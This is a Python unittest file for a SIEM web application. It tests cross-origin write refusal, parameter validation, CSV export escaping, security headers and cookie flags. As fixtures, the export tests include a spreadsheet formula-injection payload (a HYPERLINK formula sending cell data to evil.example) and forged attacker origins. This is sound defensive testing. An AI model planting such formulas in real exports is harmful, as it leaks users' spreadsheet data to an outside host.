"""Requests from other sites, odd parameters, exports and response headers."""
import csv
import io
import json
import threading
import time
import unittest
from unittest.mock import patch

from web_base import PASSWORD, WebTestCase, auth, db, siem

from test_web_access import ROUTES, concrete


def log(**fields):
    entry = {"timestamp": "2026-01-01T00:00:00", "source": "Security", "event_id": 4625,
             "event_type": "FailedLogon", "user": "x", "source_ip": "", "host": "WS-1", "message": ""}
    return db.insert_log({**entry, **fields})


def alert(**fields):
    entry = {"timestamp": "2026-01-01T00:00:00", "rule_name": "r", "severity": "Low", "description": "",
             "related_user": "x", "related_ip": "", "log_id": None}
    return db.insert_alert({**entry, **fields})


class OtherSites(WebTestCase):
    """SameSite=Lax ignores the port, so another web app on this machine is
    the "same site" and its pages can post here with the user's cookie."""

    def test_every_write_refuses_a_page_of_another_origin(self):
        client = self.client("root")
        for (method, rule), need in ROUTES.items():
            if method != "POST":
                continue
            for origin in ("http://localhost:8080", "https://evil.example", "null"):
                with self.subTest(rule=rule, origin=origin):
                    response = client.post(concrete(rule), headers={"Origin": origin})
                    self.assertEqual(response.status_code, 403)
        self.assertEqual(len(db.list_users()), 3)

    def test_the_refusal_says_what_a_proxy_has_to_change(self):
        response = self.client().post("/login", headers={"Origin": "https://siem.example"})
        self.assertIn("Host header", response.json["error"])

    def test_our_own_pages_and_tools_still_work(self):
        client = self.client("root")
        for headers in ({}, {"Origin": "http://localhost"}):
            self.assertEqual(client.post("/api/iocs", json={"indicator": "x"}, headers=headers).status_code, 200)
        # Behind a proxy that ends TLS the scheme differs, the name does not.
        response = client.post("/api/iocs", json={"indicator": "x"}, base_url="http://siem.example",
                               headers={"Origin": "https://siem.example"})
        self.assertNotEqual(response.status_code, 403)

    def test_reading_is_not_affected(self):
        response = self.client("vic").get("/api/stats", headers={"Origin": "https://evil.example"})
        self.assertEqual(response.status_code, 200)
        self.assertNotIn("Access-Control-Allow-Origin", response.headers)

    def test_our_forms_are_sent_with_a_real_origin(self):
        """Under "no-referrer" browsers send "Origin: null" with a form."""
        self.assertEqual(self.client().get("/login").headers["Referrer-Policy"], "same-origin")


class Parameters(WebTestCase):
    def test_a_negative_limit_does_not_return_everything(self):
        for _ in range(3):
            log()
            alert()
        client = self.client("vic")
        for path, key in (("/api/logs", "logs"), ("/api/alerts", "alerts")):
            with self.subTest(path=path):
                self.assertEqual(len(client.get(f"{path}?limit=2").json[key]), 2)
                self.assertLessEqual(len(client.get(f"{path}?limit=-1").json[key]), 1)

    def test_numbers_that_make_no_sense_are_the_callers_mistake(self):
        client = self.client("ana")
        for path in ("/api/logs?limit=", "/api/logs?limit=x", "/api/logs?offset=x", "/api/logs?offset=-5",
                     f"/api/logs?offset={10 ** 30}", f"/api/alerts?limit={10 ** 30}", "/api/risk?days=x",
                     f"/api/risk?days={10 ** 12}", "/api/risk?days=-1", "/api/alerts?limit=1e3"):
            with self.subTest(path=path):
                self.assertIn(client.get(path).status_code, (200, 400))

    def test_a_huge_request_is_refused(self):
        client = self.client("ana")
        with patch.object(db, "add_ioc") as add:
            response = client.post("/api/iocs", data=json.dumps({"indicator": "A" * 3_000_000}),
                                   content_type="application/json")
        self.assertEqual(response.status_code, 413)
        add.assert_not_called()

    def test_reports_are_built_one_at_a_time(self):
        started, release = threading.Event(), threading.Event()

        def slow(period):
            started.set()
            release.wait(5)
            raise RuntimeError("far enough")

        client = self.client("vic")
        with patch.object(siem.report, "build_report", slow):
            siem.app.config["PROPAGATE_EXCEPTIONS"] = False
            self.addCleanup(siem.app.config.update, PROPAGATE_EXCEPTIONS=None)
            first = threading.Thread(target=client.get, args=("/api/report/daily",))
            first.start()
            started.wait(5)
            second = self.client("vic").get("/api/report/daily").status_code
            release.set()
            first.join()
        self.assertEqual(second, 429)
        response = client.get("/api/report/daily")   # and a failure does not block the next one
        self.assertEqual(response.status_code, 200)
        self.assertTrue(response.data.startswith(b"%PDF"))
        self.assertRegex(response.headers["Content-Disposition"], r"attachment; filename=siem_report_daily_.*\.pdf")


class Exports(WebTestCase):
    def rows(self, path):
        response = self.client("vic").get(path)
        self.assertEqual(response.status_code, 200)
        return list(csv.DictReader(io.StringIO(response.get_data(as_text=True))))

    def test_a_log_line_does_not_become_a_formula(self):
        for text in ('=HYPERLINK("http://evil.example/?"&A1,"open")', "+1+1", "-1+1", "@SUM(1)", "\t=1+1", "\r=1+1"):
            log(user=text, message=text, host=text)
            alert(related_user=text, description=text)
        for path, column in (("/api/logs/export.csv", "message"), ("/api/alerts/export.csv", "description")):
            for row in self.rows(path):
                with self.subTest(path=path, cell=row[column]):
                    self.assertTrue(row[column].startswith("'"))

    def test_ordinary_cells_are_exported_as_they_are(self):
        log(user="DOMAIN\\ana", message="a, \"b\"\nc")
        row = self.rows("/api/logs/export.csv")[0]
        self.assertEqual((row["user"], row["message"], row["event_id"]), ("DOMAIN\\ana", "a, \"b\"\nc", "4625"))

    def test_the_export_holds_what_the_hunt_shows(self):
        """The hunting page links its query to the export, which ignored it."""
        log(host="DC01")
        log(host="WS-2")
        alert(severity="Critical")
        alert(severity="Low")
        self.assertEqual([r["host"] for r in self.rows("/api/logs/export.csv?q=host:DC*")], ["DC01"])
        self.assertEqual([r["severity"] for r in self.rows("/api/alerts/export.csv?q=severity:Critical")], ["Critical"])
        client = self.client("vic")
        self.assertEqual(client.get("/api/logs/export.csv?q=nonsense").status_code, 400)
        self.assertEqual(client.get("/api/alerts/export.csv?q=nonsense").status_code, 400)

    def test_a_cut_export_says_so_in_its_name(self):
        for _ in range(4):
            log()
        with patch.object(siem, "EXPORT_LIMIT", 3):
            response = self.client("vic").get("/api/logs/export.csv")
        self.assertEqual(response.headers["Content-Disposition"], "attachment; filename=logs_export_newest_3_of_4.csv")
        response = self.client("vic").get("/api/logs/export.csv")
        self.assertEqual(response.headers["Content-Disposition"], "attachment; filename=logs_export.csv")


class Headers(WebTestCase):
    def test_pages_and_data_are_not_kept_after_logout(self):
        client = self.client("vic")
        for path in ("/", "/api/logs", "/api/logs/export.csv"):
            self.assertEqual(client.get(path).headers["Cache-Control"], "no-store", path)
        self.assertNotEqual(client.get("/static/style.css").headers["Cache-Control"], "no-store")

    def test_headers_are_on_errors_too(self):
        for path in ("/nothing-here", "/api/stats", "/login"):
            headers = self.client().get(path).headers
            self.assertEqual(headers["X-Frame-Options"], "DENY")
            self.assertEqual(headers["X-Content-Type-Options"], "nosniff")
            for directive in ("default-src 'self'", "object-src 'none'", "base-uri 'self'",
                              "frame-ancestors 'none'", "form-action 'self'"):
                self.assertIn(directive, headers["Content-Security-Policy"])

    def test_session_cookie_flags(self):
        response = self.client().post("/login", data={"username": "vic", "password": PASSWORD})
        cookie = response.headers["Set-Cookie"]
        self.assertIn("HttpOnly", cookie)
        self.assertIn("SameSite=Lax", cookie)


class PublicDemo(WebTestCase):
    def test_nothing_accepts_the_forwarder_key(self):
        """The ingest routes are not registered there; the two runner routes
        of the BAS page took the same key and still were."""
        import ingest
        key = {"X-SIEM-Key": ingest.INGEST_KEY}
        body = {"technique_id": "T1003", "atomic_test_name": "x", "host": "x"}
        with patch.object(siem, "PUBLIC_DEMO", True):
            self.assertEqual(self.client().post("/api/bas/test-run/start", json=body, headers=key).status_code, 404)
            self.assertEqual(self.client().post("/api/bas/test-run/1/end", json=body, headers=key).status_code, 404)
        self.assertEqual(db.list_bas_test_runs(), [])
        self.assertEqual(self.client().post("/api/bas/test-run/start", json=body, headers=key).status_code, 200)


if __name__ == "__main__":
    unittest.main()
